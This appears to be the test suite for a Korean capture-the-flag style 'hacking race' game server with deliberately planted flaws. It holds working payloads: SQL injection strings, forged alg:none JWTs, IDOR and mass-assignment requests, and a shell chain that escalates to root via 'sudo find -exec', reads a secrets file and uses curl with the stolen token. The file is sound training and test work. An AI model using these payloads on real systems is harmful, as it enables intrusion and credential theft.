"""N1TRO GP 해킹 레이스 서버 테스트.  python tests.py"""
import base64
import http.client
import json
import os
import re
import sys
import tempfile
import threading
import time
import unittest
from pathlib import Path

HERE = Path(__file__).resolve().parent
TMP = tempfile.mkdtemp(prefix="n1gp-race-test-")
os.environ["TOWER_PATH"] = str(Path(TMP) / "tower.json")
sys.path.insert(0, str(HERE))

# 테스트는 세션을 수십 개 만든다. 매 세션마다 랩 컨테이너를 다시 만들면 13초씩 걸려
# 타임아웃이 난다. 지금 떠 있는 랩을 그대로 쓰게 한다 (import 전에 설정해야 한다).
os.environ.setdefault("LAB_RESET", "0")

import game  # noqa: E402
import server  # noqa: E402

DASHES = "—–―ㅡ"  # em, en, 가로 막대, 한글 으


def b64(obj):
    return base64.urlsafe_b64encode(json.dumps(obj, separators=(",", ":")).encode()).rstrip(b"=").decode()


class Client:
    def __init__(self, port):
        self.port = port
        self.cookie = None
        self.token = None

    def req(self, method, path, body=None, headers=None, raw=None):
        conn = http.client.HTTPConnection("127.0.0.1", self.port, timeout=10)
        h = dict(headers or {})
        data = raw
        if body is not None:
            data = json.dumps(body).encode()
            h.setdefault("Content-Type", "application/json")
        if self.cookie:
            h["Cookie"] = self.cookie
        conn.request(method, path, body=data, headers=h)
        resp = conn.getresponse()
        text = resp.read().decode("utf-8")
        set_cookie = resp.getheader("Set-Cookie")
        if set_cookie:
            self.cookie = set_cookie.split(";", 1)[0]
        conn.close()
        try:
            payload = json.loads(text)
        except ValueError:
            payload = text
        return resp.status, payload, resp

    def api(self, method, path, body=None, token=None):
        h = {"Authorization": f"Bearer {token or self.token}"}
        return self.req(method, path, body, h)

    def found(self):
        return set(self.req("GET", "/api/session/state")[1]["found"])


class RaceTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.httpd = server.Server(("127.0.0.1", 0), server.Handler)
        cls.port = cls.httpd.server_address[1]
        threading.Thread(target=cls.httpd.serve_forever, daemon=True).start()

    @classmethod
    def tearDownClass(cls):
        cls.httpd.shutdown()
        cls.httpd.server_close()

    def setUp(self):
        server.TOWER.reset()
        with server.LOCK:
            server.SESSIONS.clear()

    def race(self, name="테스터"):
        c = Client(self.port)
        st, data, _ = c.req("POST", "/api/session/start", {"driver": name})
        self.assertEqual(st, 200, data)
        self.assertNotIn("token", data)  # 브리핑 단계에서는 시계도 토큰도 없다
        st, ready, _ = c.req("POST", "/api/session/ready", {})
        self.assertEqual(st, 200, ready)
        c.token = ready["token"]
        c.ready = ready
        return c

    # 기본 -----------------------------------------------------------------

    def test_static_and_headers(self):
        c = Client(self.port)
        st, body, resp = c.req("GET", "/")
        self.assertEqual(st, 200)
        self.assertIn("default-src 'self'", resp.getheader("Content-Security-Policy"))
        for bad in ("/../server.py", "/..%2fserver.py", "/%2e%2e/game.py", "/data/tower.json"):
            self.assertEqual(c.req("GET", bad)[0], 404, bad)
        for page in ("/tower", "/booth"):
            self.assertEqual(c.req("GET", page)[0], 200, page)
        for name in ("shared.js", "track3d.js", "race3d.js", "gl3d.js", "net.js", "game3d.js", "game.css",
                     "tower.js", "tower.css"):
            self.assertEqual(c.req("GET", "/" + name)[0], 200, name)
        # 해킹 툴킷은 없다. 부스 화면은 게임 하나이고 취약점은 전부 서버 쪽에 있다.
        for gone in ("/kit", "/kit.html", "/kit.js", "/kit.css"):
            self.assertEqual(c.req("GET", gone)[0], 404, gone)

    def test_start_rules(self):
        c = Client(self.port)
        self.assertEqual(c.req("POST", "/api/session/start", {"driver": ""})[0], 400)
        self.assertEqual(c.req("POST", "/api/session/start", {"driver": "가" * 15})[0], 400)
        self.assertEqual(c.req("POST", "/api/session/start", raw=b"driver=x",
                               headers={"Content-Type": "application/x-www-form-urlencoded"})[0], 400)
        st, data, resp = c.req("POST", "/api/session/start", {"driver": " 해커​ "})
        self.assertEqual(st, 200)
        self.assertEqual(data["driver"], "해커")
        self.assertIn("HttpOnly", resp.getheader("Set-Cookie"))
        self.assertIn("SameSite=Strict", resp.getheader("Set-Cookie"))
        self.assertEqual(c.req("GET", "/api/v1/me")[0], 409)  # 준비 완료 전에는 게임 API 가 잠겨 있다
        self.assertEqual(c.req("POST", "/api/session/hint", {"vuln": "V1", "level": 1})[0], 409)
        self.assertEqual(c.req("POST", "/api/session/ready", {})[0], 200)
        self.assertEqual(c.req("POST", "/api/session/ready", {})[0], 409)

    def test_no_session(self):
        c = Client(self.port)
        self.assertEqual(c.req("GET", "/api/v1/me")[0], 401)
        c.cookie = "n1gp=deadbeef.nope"
        self.assertEqual(c.req("GET", "/api/session/state")[0], 401)

    def test_token_required(self):
        c = self.race()
        self.assertEqual(c.req("GET", "/api/v1/garage/car")[0], 401)
        st, me, _ = c.api("GET", "/api/v1/me")
        self.assertEqual((st, me["role"], me["team"], me["alg"]), (200, "driver", 7, "HS256"))
        head, body, sig = c.token.split(".")
        forged = f"{head}.{b64({**json.loads(base64.urlsafe_b64decode(body + '==')), 'role': 'race_control'})}.{sig}"
        self.assertEqual(c.api("GET", "/api/v1/me", token=forged)[0], 401)  # HS256 서명은 제대로 검사한다
        self.assertEqual(c.api("GET", "/api/v1/me", token="a.b")[0], 401)
        self.assertEqual(c.api("GET", "/api/v1/me", token=f"{b64({'alg': 'RS256'})}.{body}.{sig}")[0], 401)

    # 취약점 6개 ---------------------------------------------------------------

    def test_v1_lap_time_trusted(self):
        c = self.race()
        st, out, _ = c.api("POST", "/api/v1/laps", {"lap": 1, "lap_ms": 61234, "sectors": [20000, 21000, 20234]})
        self.assertEqual((st, out["lap_ms"]), (200, 61234))
        self.assertNotIn("V1", c.found())
        self.assertEqual(c.api("POST", "/api/v1/laps", {"lap": 2, "lap_ms": -5})[0], 400)
        self.assertEqual(c.api("POST", "/api/v1/laps", {"lap": 9, "lap_ms": 50000})[0], 400)
        st, out, _ = c.api("POST", "/api/v1/laps", {"lap": 2, "lap_ms": 1000})
        self.assertEqual((st, out["best_ms"], out["fastest_lap"]), (200, 1000, True))
        self.assertIn("V1", c.found())

    def test_v2_radio_idor(self):
        c = self.race()
        st, mine, _ = c.api("GET", "/api/v1/teams/7/radio")
        self.assertEqual(st, 200)
        self.assertNotIn("V2", c.found())
        st, apex, _ = c.api("GET", "/api/v1/teams/1/radio")
        self.assertEqual((st, apex["name"]), (200, "APEX"))
        self.assertTrue(any("engine_map" in m["text"] for m in apex["messages"]))
        self.assertFalse(any("engine_map" in m["text"] or "서버" in m["text"] for m in mine["messages"]))
        self.assertIn("V2", c.found())
        self.assertEqual(c.api("GET", "/api/v1/teams/99/radio")[0], 404)
        self.assertEqual(c.api("GET", "/api/v1/teams/abc/radio")[0], 400)

    def test_v3_mass_assignment(self):
        c = self.race()
        st, car, _ = c.api("PATCH", "/api/v1/garage/car", {"front_wing": 2, "rear_wing": 4})
        self.assertEqual((st, car["rear_wing"], car["power_kw"]), (200, 4, 740))
        self.assertNotIn("V3", c.found())
        self.assertEqual(c.api("PATCH", "/api/v1/garage/car", {"rear_wing": 9})[0], 400)
        self.assertEqual(c.api("PATCH", "/api/v1/garage/car", {"power_kw": "max"})[0], 400)
        st, car, _ = c.api("PATCH", "/api/v1/garage/car", {"rear_wing": 2, "power_kw": 960, "drs": "always",
                                                           "unknown_field": 1})
        self.assertEqual((st, car["power_kw"], car["drs"]), (200, 960, "always"))
        self.assertNotIn("unknown_field", car)
        self.assertIn("V3", c.found())

    def test_v4_negative_order(self):
        c = self.race()
        st, out, _ = c.api("POST", "/api/v1/shop/order", {"item": "n1tro", "qty": 1})
        self.assertEqual(st, 402)
        self.assertIn("보유 300", out["detail"])
        self.assertEqual(c.api("POST", "/api/v1/shop/order", {"item": "tyre_soft", "qty": 1.5})[0], 400)
        self.assertEqual(c.api("POST", "/api/v1/shop/order", {"item": "tyre_soft", "qty": 0})[0], 400)
        st, out, _ = c.api("POST", "/api/v1/shop/order", {"item": "tyre_soft", "qty": 1})
        self.assertEqual((st, out["wallet"]), (200, 180))
        self.assertNotIn("V4", c.found())
        st, out, _ = c.api("POST", "/api/v1/shop/order", {"item": "tyre_hard", "qty": -100})
        self.assertEqual((st, out["wallet"]), (200, 7180))
        self.assertIn("V4", c.found())
        st, out, _ = c.api("POST", "/api/v1/shop/order", {"item": "n1tro", "qty": 1})
        self.assertEqual((st, out["owned"]["n1tro"]), (200, 1))
        st, out, _ = c.api("POST", "/api/v1/pit/tyres", {"compound": "soft"})
        self.assertEqual((st, out["owned"]["tyre_soft"]), (200, 0))
        self.assertEqual(c.api("POST", "/api/v1/pit/tyres", {"compound": "soft"})[0], 409)

    # 레드팀 체인 -------------------------------------------------------------
    # V5 는 체인 1단계로 옮겼다. 검색은 이제 lab/ 의 PostgreSQL 로 간다.
    # 이 테스트들은 랩이 떠 있어야 한다 (py -I lab/reset.py). 안 떠 있으면 건너뛴다.

    def lab_up(self):
        import lab_link
        return lab_link.lab_health().get("ok") is True

    def test_chain_entry_is_the_search_box(self):
        if not self.lab_up():
            self.skipTest("부스 랩이 떠 있지 않습니다. lab/reset.py 로 띄우고 다시 돌리세요.")
        c = self.race()
        from urllib.parse import quote
        st, out, _ = c.req("GET", "/api/v1/standings?driver=")
        self.assertEqual(st, 200)
        self.assertEqual(len(out["rows"]), 10)              # 보이는 드라이버 10명
        self.assertEqual(out["chain"]["done"], 0)           # 평범한 검색은 진행 없음
        self.assertEqual(out["chain"]["current"], "S1")
        self.assertFalse(out["chain"]["shell_unlocked"])

        # 따옴표 하나는 에러만 드러낸다. 그것만으로는 단계 통과가 아니다.
        st, out, _ = c.req("GET", "/api/v1/standings?driver=" + quote("'", safe=""))
        self.assertEqual(st, 200)
        self.assertIn("unterminated quoted string", out["db_error"])
        self.assertEqual(out["chain"]["done"], 0)

        # 숨은 운영 메모가 나오면 1단계 통과.
        st, out, _ = c.req("GET", "/api/v1/standings?driver=" + quote("' OR 1=1 --", safe=""))
        self.assertEqual(st, 200)
        self.assertTrue(any("레이스 컨트롤 메모" in str(c2) for r in out["rows"] for c2 in r))
        self.assertEqual(out["chain"]["done"], 1)
        self.assertEqual(out["chain"]["current"], "S2")

    def test_chain_shell_is_gated_on_stage_two(self):
        if not self.lab_up():
            self.skipTest("부스 랩이 떠 있지 않습니다.")
        import lab_link
        from urllib.parse import quote
        c = self.race()
        # 2단계 전에는 셸이 잠겨 있다.
        st, out, _ = c.api("POST", "/api/v1/chain/shell", {"cmd": "id"})
        self.assertEqual((st, out["error"]), (409, "shell_locked"))

        payload = lab_link.shell_payload("id", "t")
        st, out, _ = c.req("GET", "/api/v1/standings?driver=" + quote(payload, safe=""))
        self.assertEqual(st, 200)
        self.assertEqual(out["chain"]["done"], 2)           # 1단계도 함께 인정된다
        self.assertTrue(out["chain"]["shell_unlocked"])

        # 이제 셸이 열린다. 명령은 2단계 구문으로 감싸여 나간다.
        st, out, _ = c.api("POST", "/api/v1/chain/shell", {"cmd": "id"})
        self.assertEqual(st, 200)
        self.assertTrue(any("(postgres)" in x for x in out["lines"]))
        self.assertEqual(c.api("POST", "/api/v1/chain/shell", {"cmd": ""})[0], 400)

    def test_chain_root_then_flag(self):
        if not self.lab_up():
            self.skipTest("부스 랩이 떠 있지 않습니다.")
        import lab_link
        from urllib.parse import quote
        c = self.race()
        payload = lab_link.shell_payload("id", "t")
        c.req("GET", "/api/v1/standings?driver=" + quote(payload, safe=""))

        st, out, _ = c.api("POST", "/api/v1/chain/shell", {"cmd": r"sudo find . -exec id \; -quit"})
        self.assertEqual(st, 200)
        self.assertTrue(any("uid=0(root)" in x for x in out["lines"]))
        self.assertEqual(len(out["lines"]), 1)              # -quit 가 한 줄로 끊는다
        self.assertEqual(out["chain"]["done"], 3)

        st, out, _ = c.api("POST", "/api/v1/chain/shell",
                           {"cmd": r"sudo find /root/backup/design.env -exec cat {} \;"})
        blob = "\n".join(out["lines"])
        m = re.search(r"DESIGN_TOKEN=(\S+)", blob)
        u = re.search(r"DESIGN_URL=(\S+)", blob)
        self.assertTrue(m and u, blob)

        st, out, _ = c.api("POST", "/api/v1/chain/shell",
                           {"cmd": "curl -s -H 'Authorization: Bearer %s' %s" % (m.group(1), u.group(1))})
        self.assertEqual(st, 200)
        self.assertTrue(any("TEAM_N1TRO{" in x for x in out["lines"]), out["lines"])
        self.assertEqual(out["chain"]["done"], 4)
        self.assertIsNone(out["chain"]["current"])
        self.assertEqual(out["chain"]["points"], out["chain"]["max_points"])

    def test_chain_hints_open_on_their_own(self):
        import lab_link
        cs = lab_link.ChainState(flag="TEAM_N1TRO{test_only}", now=0.0)
        self.assertEqual(cs.tick(29.0), [])
        opened = cs.tick(30.0)
        self.assertEqual([(s, l) for s, l, _ in opened], [("S1", 1)])
        self.assertEqual([(s, l) for s, l, _ in cs.tick(60.0)], [("S1", 2)])
        self.assertEqual(cs.points(), -2 * lab_link.HINT_COST)
        # 단계를 풀면 다음 단계 시계가 그 시점부터 다시 시작한다.
        cs.observe({"rows": [[None, "[레이스 컨트롤 메모] x", None, None]]}, 70.0)
        self.assertEqual(cs.current(), "S2")
        self.assertEqual(cs.tick(114.0), [])
        self.assertEqual([(s, l) for s, l, _ in cs.tick(115.0)], [("S2", 1)])

    def test_chain_credits_lower_stages(self):
        import lab_link
        cs = lab_link.ChainState(flag="TEAM_N1TRO{test_only}", now=0.0)
        cs.observe({"rows": [[None, "uid=0(root) gid=0(root)", None, None]]}, 5.0)
        self.assertEqual(sorted(cs.found), ["S1", "S2", "S3"])
        self.assertEqual(cs.board(6.0)["current"], "S4")

    def test_chain_payload_escapes_single_quotes(self):
        import lab_link
        p = lab_link.shell_payload("curl -H 'Authorization: Bearer x'")
        self.assertIn("''Authorization: Bearer x''", p)
        self.assertNotIn("'Authorization", p.replace("''Authorization", ""))

    def test_v5_sqlite_is_boxed(self):
        c = self.race()
        bad = [
            "' UNION SELECT 1,2,randomblob(1000000),4,5 --",
            "' UNION SELECT 1,2,load_extension('x'),4,5 --",
            "' UNION SELECT 1,2,(WITH RECURSIVE r(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM r) SELECT max(x) FROM r),4,5 --",
            "' UNION SELECT 1,2,printf('%.*c', 100000, 'x'),4,5 --",
            "'; ATTACH DATABASE 'x.db' AS x; --",
            "' UNION SELECT 1,2,sql,4,5 FROM pragma_table_info('drivers') --",
        ]
        from urllib.parse import quote
        for q in bad:
            st, out, _ = c.req("GET", "/api/v1/standings?driver=" + quote(q))
            # 막히면 500, 길이 제한에 걸린 printf 는 NULL 로 끝난다. 어느 쪽이든 큰 값은 못 만든다.
            self.assertTrue(st == 500 or (st == 200 and len(json.dumps(out)) < 5000), (q, st))
        self.assertFalse(Path("x.db").exists())

    def test_v6_alg_none(self):
        c = self.race()
        st, out, _ = c.api("POST", "/api/v1/race-control/protests", {"car": 1, "reason": "트랙 리밋"})
        self.assertEqual((st, out["review"]["via"]), (200, "POST /api/v1/race-control/penalties"))
        st, out, _ = c.api("POST", "/api/v1/race-control/penalties", {"car": 1, "action": "black_flag"})
        self.assertEqual(st, 403)
        self.assertIn("race_control", out["detail"])
        claims = {"sub": "테스터", "team": 7, "car": 7, "role": "race_control"}
        none_token = f"{b64({'alg': 'none', 'typ': 'JWT'})}.{b64(claims)}."
        st, out, _ = c.api("POST", "/api/v1/race-control/penalties", {"car": 7, "action": "black_flag"}, none_token)
        self.assertEqual(st, 400)  # 자기 차는 못 고른다
        st, out, _ = c.api("POST", "/api/v1/race-control/penalties", {"car": 1, "action": "black_flag"}, none_token)
        self.assertEqual(st, 200, out)
        state = c.req("GET", "/api/session/state")[1]
        self.assertIn("V6", state["found"])
        self.assertTrue(any(e["type"] == "race_control" and e["car"] == 1 for e in state["events"]))
        st, out, _ = c.api("POST", "/api/v1/race-control/penalties",
                           {"car": 3, "action": "time_penalty", "seconds": 30}, none_token)
        self.assertEqual(st, 200)
        msgs = c.req("GET", "/api/v1/race-control/messages")[1]["messages"]
        self.assertTrue(any("블랙 플래그" in m["text"] for m in msgs))

    # 세션과 점수 ---------------------------------------------------------------

    def test_sessions_are_isolated(self):
        a, b = self.race("에이"), self.race("비")
        a.api("PATCH", "/api/v1/garage/car", {"power_kw": 999})
        self.assertEqual(b.api("GET", "/api/v1/garage/car")[1]["power_kw"], 740)
        # A 의 토큰을 B 쿠키로 써도 B 세션 키로 검사하므로 통과하지 못한다
        self.assertEqual(b.api("GET", "/api/v1/garage/car", token=a.token)[0], 401)
        self.assertEqual(a.found(), {"V3"})
        self.assertEqual(b.found(), set())

    def test_hints_cost_points(self):
        c = self.race()
        st, h, _ = c.req("POST", "/api/session/hint", {"vuln": "V2", "level": 1})
        self.assertEqual((st, h["points"]), (200, -20))
        c.req("POST", "/api/session/hint", {"vuln": "V2", "level": 1})  # 같은 힌트를 다시 봐도 한 번만 깎는다
        self.assertEqual(c.req("GET", "/api/session/state")[1]["points"], -20)
        self.assertEqual(c.req("POST", "/api/session/hint", {"vuln": "V9", "level": 1})[0], 400)
        c.api("GET", "/api/v1/teams/1/radio")
        self.assertEqual(c.req("GET", "/api/session/state")[1]["points"], 80)

    def test_finish_classification_and_tower(self):
        c = self.race("정직")
        for lap in range(1, game.LAPS + 1):
            c.api("POST", "/api/v1/laps", {"lap": lap, "lap_ms": 80000})
        st, res, _ = c.req("POST", "/api/session/finish", {"reason": "flag"})
        self.assertEqual(st, 200)
        self.assertTrue(res["finished"])
        self.assertEqual(res["race_pos"], 10)
        self.assertEqual(res["points"], 1)
        self.assertEqual(res["clean_ms"], 80000)
        self.assertEqual(res["ranks"]["circuit"]["pos"], 1)
        self.assertIsNone(res["ranks"]["hack"])
        self.assertEqual(c.api("GET", "/api/v1/me")[0], 410)  # 끝난 세션의 게임 API 는 닫힌다

        h = self.race("해커")
        claims = {"sub": "해커", "team": 7, "car": 7, "role": "race_control"}
        tok = f"{b64({'alg': 'none'})}.{b64(claims)}."
        h.api("POST", "/api/v1/race-control/penalties", {"car": 1, "action": "black_flag"}, tok)
        for lap in range(1, game.LAPS + 1):
            h.api("POST", "/api/v1/laps", {"lap": lap, "lap_ms": 1000})
        res = h.req("POST", "/api/session/finish", {"reason": "flag"})[1]
        self.assertEqual(res["race_pos"], 1)
        self.assertEqual(res["found"], ["V1", "V6"])
        self.assertEqual(res["points"], 425)  # V6 300 + V1 100 + 1위 25
        dsq = next(r for r in res["classification"] if r["car"] == 1)
        self.assertTrue(dsq["dsq"])
        self.assertIsNone(dsq["pos"])
        self.assertIsNone(res["clean_ms"])  # 위조 랩은 서킷 레코드에 못 들어간다
        tower = c.req("GET", "/api/tower")[1]
        self.assertEqual([r["driver"] for r in tower["boards"]["hack"]], ["해커"])
        self.assertEqual([r["driver"] for r in tower["boards"]["circuit"]], ["정직"])
        self.assertEqual(tower["count"], 2)

    def test_cap_finishes_and_records(self):
        c = self.race("시간초과")
        c.api("GET", "/api/v1/teams/2/radio")
        s = next(iter(server.SESSIONS.values()))
        with s.lock:
            s.cap_at = time.monotonic() - 1
        st, out, _ = c.req("GET", "/api/session/state")
        self.assertTrue(out["done"])
        self.assertEqual(out["result"]["reason"], "cap")
        self.assertFalse(out["result"]["finished"])
        self.assertEqual(out["result"]["points"], 100)
        self.assertEqual(c.req("GET", "/api/tower")[1]["boards"]["hack"][0]["driver"], "시간초과")

    def test_speed_trap_and_clean_laps(self):
        c = self.race("트랩")
        c.api("POST", "/api/v1/laps", {"lap": 1, "lap_ms": 61000, "trap_kmh": 312.4, "clean": True})
        c.api("POST", "/api/v1/laps", {"lap": 2, "lap_ms": 59000, "trap_kmh": 1999.9, "clean": False})
        self.assertEqual(c.api("POST", "/api/v1/laps", {"lap": 3, "lap_ms": 60000, "trap_kmh": -1})[0], 400)
        res = c.req("POST", "/api/session/finish", {"reason": "quit"})[1]
        self.assertEqual(res["clean_ms"], 61000)  # 메모리 조작이 감지된 랩은 서킷 레코드에서 빠진다
        self.assertEqual(res["trap_kmh"], 1999.9)  # 스피드 트랩은 해킹 허용 부문
        tower = c.req("GET", "/api/tower")[1]
        self.assertEqual(tower["boards"]["trap"][0]["trap_kmh"], 1999.9)
        d = self.race("트랩")  # 같은 드라이버가 더 느린 기록을 내도 최고 기록이 남는다
        d.api("POST", "/api/v1/laps", {"lap": 1, "lap_ms": 65000, "trap_kmh": 200})
        d.req("POST", "/api/session/finish", {"reason": "quit"})
        tower = d.req("GET", "/api/tower")[1]
        self.assertEqual([(r["driver"], r["clean_ms"]) for r in tower["boards"]["circuit"]], [("트랩", 61000)])

    def test_rate_limit_and_body_limit(self):
        c = self.race()
        codes = [c.req("GET", "/api/v1/teams")[0] for _ in range(game.RATE_MAX + 5)]
        self.assertIn(429, codes)
        time.sleep(game.RATE_WINDOW_S + 0.1)
        big = {"item": "tyre_soft", "qty": 1, "pad": "x" * (server.MAX_BODY + 10)}
        self.assertEqual(c.api("POST", "/api/v1/shop/order", big)[0], 400)
        self.assertEqual(c.req("GET", "/api/v1/teams")[0], 200)

    def test_one_server_per_port(self):
        # 실행 파일을 두 번 눌러도 같은 포트에 서버가 하나 더 뜨면 안 된다 (윈도의 SO_REUSEADDR 함정)
        try:
            extra = server.Server(("127.0.0.1", self.port), server.Handler)
        except OSError:
            extra = None
        if extra is not None:
            extra.server_close()
        self.assertIsNone(extra, "같은 포트에 서버가 두 개 떴습니다")
        self.assertTrue(server.already_running("127.0.0.1", self.port))
        import socket
        with socket.socket() as s:
            s.bind(("127.0.0.1", 0))
            free = s.getsockname()[1]
        self.assertFalse(server.already_running("127.0.0.1", free))

    def test_windows_launcher(self):
        data = (HERE / "start-windows.bat").read_bytes()
        self.assertFalse(data.startswith(b"\xef\xbb\xbf"), "BOM 이 있으면 첫 줄이 깨집니다")
        self.assertNotIn(b"\n", data.replace(b"\r\n", b""), "윈도 배치 파일은 CRLF 줄바꿈이어야 합니다")
        text = data.decode("utf-8")
        self.assertIn("server.py", text)
        self.assertIn("8079/booth", text)

    def test_no_dash_characters(self):
        files = ([HERE / "game.py", HERE / "server.py", HERE / "README.md", HERE / "start-windows.bat"]
                 + sorted((HERE / "public").glob("*.*")))
        for f in files:
            if f.suffix in (".py", ".js", ".html", ".css", ".md", ".bat"):
                text = f.read_text(encoding="utf-8")
                for ch in DASHES:
                    self.assertNotIn(ch, text, f"{f.name} 에 대시 문자 {ch!r}")

    def test_ideal_constants(self):
        self.assertLess(game.FORGED_LAP_MS, game.CHAMPION_BEST_MS)
        self.assertTrue(re.fullmatch(r"#[0-9a-f]{6}", game.TEAMS[0][5]))


def tearDownModule():
    import shutil
    shutil.rmtree(TMP, ignore_errors=True)  # 테스트용 타워 파일을 남기지 않는다


if __name__ == "__main__":
    unittest.main(verbosity=2)
